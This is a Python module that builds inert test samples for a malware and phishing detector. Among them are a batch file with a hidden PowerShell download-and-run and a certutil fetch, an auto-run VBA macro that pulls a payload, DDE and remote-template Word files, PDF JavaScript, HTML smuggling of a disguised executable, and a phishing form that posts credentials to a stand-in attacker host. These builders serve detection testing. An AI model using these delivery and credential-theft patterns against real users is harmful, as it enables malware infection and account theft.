"""Builders for inert test files. Nothing here is real malware.

Each sample reproduces the *structure* a detector looks for (macro keywords,
LNK fields, smuggling code, archive layout) with harmless content.
"""

from __future__ import annotations

import base64
import gzip
import io
import shutil
import struct
import subprocess
import zipfile
from pathlib import Path

EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
DISTLIB = Path(__import__("pip").__file__).parent / "_vendor" / "distlib"


def benign_pe() -> bytes | None:
    """A real, benign Windows program (pip's own launcher stub)."""
    path = DISTLIB / "t64.exe"
    return path.read_bytes() if path.is_file() else None


def fake_pe(extra: bytes = b"") -> bytes:
    return b"MZ" + b"\x00" * 62 + b"inert test bytes" + extra


def zip_bytes(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


def encrypted_zip(tmp: Path, members: dict[str, bytes], password: str) -> bytes | None:
    """ZipCrypto archive via the `zip` CLI (Python can't write encrypted zips)."""
    if shutil.which("zip") is None:
        return None
    src = tmp / "src"
    src.mkdir(exist_ok=True)
    for name, data in members.items():
        (src / name).write_bytes(data)
    out = tmp / "enc.zip"
    subprocess.run(["zip", "-q", "-P", password, str(out), *members], cwd=src, check=True)
    return out.read_bytes()


def encrypted_7z(members: dict[str, bytes], password: str) -> bytes:
    import py7zr

    buf = io.BytesIO()
    with py7zr.SevenZipFile(buf, "w", password=password, header_encryption=True) as arc:
        for name, data in members.items():
            arc.writestr(data, name)
    return buf.getvalue()


def zip_bomb() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("zeros.bin", b"\x00" * 30_000_000)
    return buf.getvalue()


def gzip_bytes(data: bytes) -> bytes:
    return gzip.compress(data)


def ps_encoded(command: str) -> str:
    return base64.b64encode(command.encode("utf-16-le")).decode()


def malicious_bat() -> bytes:
    inner = "IEX (New-Object Net.WebClient).DownloadString('https://stage2.evil-cdn.example/a.ps1')"
    return (
        "@echo off\r\n"
        f"powershell.exe -NoP -W Hidden -enc {ps_encoded(inner)}\r\n"
        "certutil -urlcache -split -f http://198.51.100.20/p.exe %TEMP%\\p.exe\r\n"
    ).encode()


def vba_source() -> bytes:
    return (
        b"Sub AutoOpen()\r\n"
        b'  Dim u: u = "https://dl.evil-cdn.example/payload.exe"\r\n'
        b'  CreateObject("WScript.Shell").Run "powershell -c iwr " & u\r\n'
        b"End Sub\r\n"
    )


def ooxml(
    document_xml: bytes, rels: bytes | None = None, extra: dict[str, bytes] | None = None
) -> bytes:
    members = {
        "[Content_Types].xml": b'<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        "word/document.xml": document_xml,
    }
    if rels is not None:
        members["word/_rels/settings.xml.rels"] = rels
    members.update(extra or {})
    return zip_bytes(members)


def remote_template_docx() -> bytes:
    rels = (
        b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
        b'relationships/attachedTemplate" Target="https://templates.evil-cdn.example/t.dotm" '
        b'TargetMode="External"/></Relationships>'
    )
    return ooxml(b"<w:document><w:body>Invoice</w:body></w:document>", rels)


def dde_docx() -> bytes:
    doc = (
        b"<w:document><w:body><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "
        b'"/k calc.exe" </w:instrText></w:r></w:body></w:document>'
    )
    return ooxml(doc)


def pdf_with_js(obfuscated: bool = False) -> bytes:
    import zlib

    name = b"/J#61vaScript" if obfuscated else b"/JavaScript"
    hidden = zlib.compress(
        b"<< /Type /Action /S " + name + b" /JS (app.alert('x'); this.exportDataObject()) >>"
    )
    return (
        b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 3 0 R /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [4 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Length "
        + str(len(hidden)).encode()
        + b" /Filter /FlateDecode >>\nstream\n"
        + hidden
        + b"\nendstream endobj\n4 0 obj << /Type /Page "
        b"/Annots [<< /A << /URI (https://pdf-phish.evil-cdn.example/login) >> >>] >> endobj\n"
        b"%%EOF\n"
    )


def clean_pdf() -> bytes:
    return (
        b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Count 1 /Kids [3 0 R] >> endobj\n"
        b"3 0 obj << /Type /Page >> endobj\n%%EOF\n"
    )


def lnk(target: str, arguments: str, icon: str = "C:\\Windows\\System32\\shell32.dll") -> bytes:
    flags = 0x08 | 0x20 | 0x40 | 0x80  # relative path, arguments, icon, unicode
    header = struct.pack(
        "<I16sI", 0x4C, b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46", flags
    )
    header += b"\x00" * (0x3C - len(header)) + struct.pack("<I", 7) + b"\x00" * 12
    assert len(header) == 76

    def string(value: str) -> bytes:
        return struct.pack("<H", len(value)) + value.encode("utf-16-le")

    return header + string(target) + string(arguments) + string(icon) + b"\x00\x00\x00\x00"


def smuggling_html() -> bytes:
    payload = base64.b64encode(
        zip_bytes({"Invoice.pdf.exe": fake_pe(bytes(range(256)) * 8)})
    ).decode()
    return f"""<html><body><script>
var d = "{payload}";
var b = new Blob([Uint8Array.from(atob(d), c => c.charCodeAt(0))], {{type: "application/zip"}});
var a = document.createElement("a"); a.href = URL.createObjectURL(b);
a.download = "Invoice.zip"; a.click();
</script></body></html>""".encode()


def phishing_html() -> bytes:
    return b"""<html><body><h1>Microsoft 365</h1>
<form action="https://collect.evil-cdn.example/owa.php" method="post">
<input type="email" name="u" value="victim@corp.example">
<input type="password" name="p"></form>
<script>fetch("https://api.telegram.org/bot123456789:AAEhBP0av18_ABCDEFGHIJKLMNOPQRSTUVWXYZ/sendMessage")</script>
</body></html>"""


def onenote(payload: bytes) -> bytes:
    guid = bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac")
    header = bytes.fromhex("e4525c7b8cd8a74daeb15378d02996d3") + b"\x00" * 64
    return header + guid + struct.pack("<QIQ", len(payload), 0, 0) + payload + b"\x00" * 16


def svg_with_script() -> bytes:
    return b'<svg xmlns="http://www.w3.org/2000/svg"><script>window.location="https://evil-cdn.example/x"</script></svg>'
